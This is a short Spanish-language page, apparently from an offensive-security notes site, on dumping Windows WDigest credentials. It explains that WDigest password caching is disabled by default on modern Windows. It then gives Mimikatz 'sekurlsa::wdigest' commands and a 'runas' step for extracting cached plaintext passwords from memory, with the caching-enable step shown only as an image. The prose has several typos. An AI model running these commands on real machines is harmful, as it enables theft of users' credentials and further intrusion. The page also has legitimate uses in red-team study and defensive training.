# WDigest

WDigest Authentication es un tipo protocolo de challenge/response introduido en Windows XP. Primeramente usado por LDAP y basado en autentificación web.

Por defecto, ell almacenameinto de caché de contraseñas de WDigest está deshabilitada en las versiones modernas de sistemas operativos.

## WDigest - Default Dumping: Mimikatz

```sh
./mimikatz.exe sekurlsa::wdigest
```

## WDigest - Enable Credential Caching

<figure><img src="../../../.gitbook/assets/image (12).png" alt=""><figcaption></figcaption></figure>

## WDigest - Enabled Credential Caching: mimikatz

<pre class="language-sh"><code class="lang-sh"><strong>runas /user:stealhops cmd
</strong></code></pre>

<pre class="language-sh"><code class="lang-sh"><strong>./mimikatz.exe sekurlsa::wdigest
</strong></code></pre>
